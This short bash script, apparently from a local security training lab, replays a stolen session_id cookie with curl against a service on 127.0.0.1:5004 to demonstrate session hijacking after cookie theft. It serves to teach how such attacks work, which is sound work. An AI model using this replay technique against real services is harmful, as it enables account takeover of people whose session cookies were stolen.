#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
source ../../common/lib.sh

# ./reuse-cookie.sh <value>   e.g. ./reuse-cookie.sh 3fa9c2d41b7e8a05
# Paste only the value after session_id= that you saw in the collector window.
need curl
if [ $# -ne 1 ]; then
  echo "Usage: ./reuse-cookie.sh <stolen session_id value>"
  exit 1
fi
curl --cookie "session_id=$1" http://127.0.0.1:5004/
